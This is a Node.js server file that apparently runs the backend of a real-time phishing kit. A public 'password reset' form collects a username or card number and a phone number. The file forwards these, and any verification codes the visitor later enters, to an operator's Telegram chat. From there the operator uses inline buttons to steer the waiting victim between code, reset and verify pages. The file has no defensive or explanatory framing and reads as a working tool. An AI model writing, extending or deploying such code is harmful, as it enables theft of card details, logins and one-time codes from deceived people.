require('dotenv').config();
const express = require('express');
const bodyParser = require('body-parser');
const TelegramBot = require('node-telegram-bot-api');
const path = require('path');

const app = express();
const PORT = process.env.PORT || 3000;


const TELEGRAM_BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
const TELEGRAM_CHAT_ID = process.env.TELEGRAM_CHAT_ID;

if (!TELEGRAM_BOT_TOKEN || !TELEGRAM_CHAT_ID) {
    console.warn('⚠️  Warning: TELEGRAM_BOT_TOKEN or TELEGRAM_CHAT_ID not set in .env file');
}

const bot = TELEGRAM_BOT_TOKEN ? new TelegramBot(TELEGRAM_BOT_TOKEN, { polling: true }) : null;


app.use(bodyParser.json());
app.use(bodyParser.urlencoded({ extended: true }));
app.use(express.static('public'));


const userSessions = new Map();


if (bot) {
    bot.on('message', (msg) => {
        const chatId = msg.chat.id;
        console.log(`Received message from chat ID: ${chatId}`);
    });

    bot.on('callback_query', async (callbackQuery) => {
        const message = callbackQuery.message;
        const data = callbackQuery.data;
        const chatId = message.chat.id;

       
        const [action, sessionId] = data.split(':');
        const session = userSessions.get(sessionId);

        if (!session) {
            bot.answerCallbackQuery(callbackQuery.id, {
                text: 'Session expired or invalid',
                show_alert: true
            });
            return;
        }

        
        if (action === 'sendcode') {
            
            const verificationCode = Math.floor(100000 + Math.random() * 900000).toString();
            session.verificationCode = verificationCode;
            userSessions.set(sessionId, session);

           
            const phoneNumber = `${session.countryCode}${session.phoneNumber}`;
            const smsStatus = '📋 Code generated (Mock Mode - No SMS sent)';
            
            console.log(`📋 Mock SMS to ${phoneNumber}: ${verificationCode}`);

            
            const codeMessage = `� *VERIFICATION CODE*\n\n` +
                              `━━━━━━━━━━━━━━━━━━\n` +
                              `       *${verificationCode}*\n` +
                              `━━━━━━━━━━━━━━━━━━\n\n` +
                              `📱 Phone: ${phoneNumber}\n` +
                              `👤 Username/Card: \`${session.username}\`\n\n` +
                              `Choose where to send the user:`;

            const keyboard = {
                inline_keyboard: [
                    [
                        { text: '🔢 Send to Code Page', callback_data: `code:${sessionId}` }
                    ],
                    [
                        { text: '🔄 Send to Reset Page', callback_data: `reset:${sessionId}` }
                    ],
                    [
                        { text: '✅ Send to Verify Page', callback_data: `verify:${sessionId}` }
                    ]
                ]
            };

            try {
                await bot.editMessageText(codeMessage, {
                    chat_id: chatId,
                    message_id: message.message_id,
                    parse_mode: 'Markdown',
                    reply_markup: keyboard
                });
            } catch (editError) {
                console.error('editMessageText failed, sending new message:', editError.message);
                await bot.sendMessage(chatId, codeMessage, {
                    parse_mode: 'Markdown',
                    reply_markup: keyboard
                });
            }

            bot.answerCallbackQuery(callbackQuery.id, {
                text: `Code: ${verificationCode}`,
                show_alert: true
            });
            return;
        }

        let pageUrl = '';
        let pageName = '';

        switch(action) {
            case 'code':
                pageUrl = `/code.html?session=${sessionId}`;
                pageName = 'Code Verification Page';
                break;
            case 'reset':
                pageUrl = `/reset.html?session=${sessionId}`;
                pageName = 'Password Reset Page';
                break;
            case 'verify':
                pageUrl = `/verify.html?session=${sessionId}`;
                pageName = 'Verification Page';
                break;
            default:
                bot.answerCallbackQuery(callbackQuery.id, {
                    text: 'Invalid action',
                    show_alert: true
                });
                return;
        }

       
        session.redirect = true;
        session.redirectUrl = pageUrl;
        session.redirectTo = pageName;
        userSessions.set(sessionId, session);

        
        const responseText = `✅ *User Redirected*\n\n` +
                           `Page: ${pageName}\n` +
                           `Username/Card: \`${session.username}\`\n` +
                           `Phone: ${session.countryCode} ${session.phoneNumber}`;

        await bot.editMessageText(responseText, {
            chat_id: chatId,
            message_id: message.message_id,
            parse_mode: 'Markdown'
        });

        bot.answerCallbackQuery(callbackQuery.id, {
            text: `✅ Redirected to ${pageName}!`
        });
    });
}


app.post('/api/submit-verification', async (req, res) => {
    try {
        const { username, countryCode, phoneNumber } = req.body;

        if (!username || !phoneNumber) {
            return res.status(400).json({ 
                success: false, 
                message: 'Username and phone number are required' 
            });
        }

        
        const sessionId = Date.now().toString() + Math.random().toString(36).substr(2, 9);
        const sessionData = {
            username,
            countryCode,
            phoneNumber,
            timestamp: new Date().toISOString(),
            redirect: false,
            redirectUrl: null,
            redirectTo: null,
            verificationCode: null,
            codeVerified: false
        };
        
        userSessions.set(sessionId, sessionData);

        
        setTimeout(() => {
            userSessions.delete(sessionId);
        }, 60 * 60 * 1000);

        
        if (bot && TELEGRAM_CHAT_ID) {
            const message = `🔔 *New Password Reset Request*\n\n` +
                          `📝 Username/Card: \`${username}\`\n` +
                          `📱 Phone: ${countryCode} ${phoneNumber}\n` +
                          `🕐 Time: ${new Date().toLocaleString()}\n` +
                          `👤 User is waiting on loading page...\n\n` +
                          `Choose where to send the user:`;

            const keyboard = {
                inline_keyboard: [
                    [
                        { text: 'Generate & Send Code', callback_data: `sendcode:${sessionId}` }
                    ],
                    [
                        { text: 'Send to Code Page', callback_data: `code:${sessionId}` }
                    ],
                    [
                        { text: 'Send to Reset Page', callback_data: `reset:${sessionId}` }
                    ],
                    [
                        { text: 'Send to Verify Page', callback_data: `verify:${sessionId}` }
                    ]
                ]
            };

            await bot.sendMessage(TELEGRAM_CHAT_ID, message, {
                parse_mode: 'Markdown',
                reply_markup: keyboard
            });

            console.log(`✅ Telegram notification sent for session: ${sessionId}`);
        }

        res.json({ 
            success: true, 
            message: 'Verification request submitted successfully',
            sessionId: sessionId
        });

    } catch (error) {
        console.error('Error processing verification:', error);
        res.status(500).json({ 
            success: false, 
            message: 'Server error occurred' 
        });
    }
});


app.get('/api/session/:sessionId', (req, res) => {
    const session = userSessions.get(req.params.sessionId);
    if (session) {
        res.json({ success: true, session });
    } else {
        res.status(404).json({ success: false, message: 'Session not found' });
    }
});


app.get('/api/check-redirect/:sessionId', (req, res) => {
    const session = userSessions.get(req.params.sessionId);
    
    if (!session) {
        return res.status(404).json({ 
            success: false, 
            message: 'Session not found or expired' 
        });
    }

    if (session.redirect) {
        res.json({ 
            success: true,
            redirect: true,
            redirectUrl: session.redirectUrl,
            redirectTo: session.redirectTo
        });
    } else {
        res.json({ 
            success: true,
            redirect: false,
            message: 'Waiting for admin action'
        });
    }
});


app.post('/api/verify-code', async (req, res) => {
    try {
        const { sessionId, code } = req.body;

        if (!sessionId || !code) {
            return res.status(400).json({
                success: false,
                message: 'Session ID and code are required'
            });
        }

        const session = userSessions.get(sessionId);

        if (!session) {
            return res.status(404).json({
                success: false,
                message: 'Session not found or expired'
            });
        }

        if (!session.verificationCode) {
            return res.status(400).json({
                success: false,
                message: 'No verification code has been generated for this session'
            });
        }

        if (session.verificationCode === code) {
            session.codeVerified = true;
            session.redirect = false; 
            userSessions.set(sessionId, session);

            
            if (bot && TELEGRAM_CHAT_ID) {
                const successMessage = `✅ *Code Verified Successfully*\n\n` +
                                     `Username/Card: \`${session.username}\`\n` +
                                     `Phone: ${session.countryCode} ${session.phoneNumber}\n` +
                                     `Code Entered: \`${code}\`\n\n` +
                                     `Choose where to send the user:`;

                const keyboard = {
                    inline_keyboard: [
                        [
                            { text: '🔢 Send to Code Page', callback_data: `code:${sessionId}` }
                        ],
                        [
                            { text: '🔄 Send to Reset Page', callback_data: `reset:${sessionId}` }
                        ],
                        [
                            { text: '✅ Send to Verify Page', callback_data: `verify:${sessionId}` }
                        ]
                    ]
                };

                await bot.sendMessage(TELEGRAM_CHAT_ID, successMessage, {
                    parse_mode: 'Markdown',
                    reply_markup: keyboard
                });
            }

            return res.json({
                success: true,
                message: 'Code verified successfully'
            });
        } else {
            return res.status(400).json({
                success: false,
                message: 'Invalid verification code'
            });
        }

    } catch (error) {
        console.error('Error verifying code:', error);
        res.status(500).json({
            success: false,
            message: 'Server error occurred'
        });
    }
});


app.get('/', (req, res) => {
    res.sendFile(path.join(__dirname, 'public', 'index.html'));
});


app.listen(PORT, () => {
    console.log(`🚀 Server running on http://localhost:${PORT}`);
    if (bot) {
        console.log('✅ Telegram bot is active and listening');
    } else {
        console.log('⚠️  Telegram bot is not configured');
    }
});
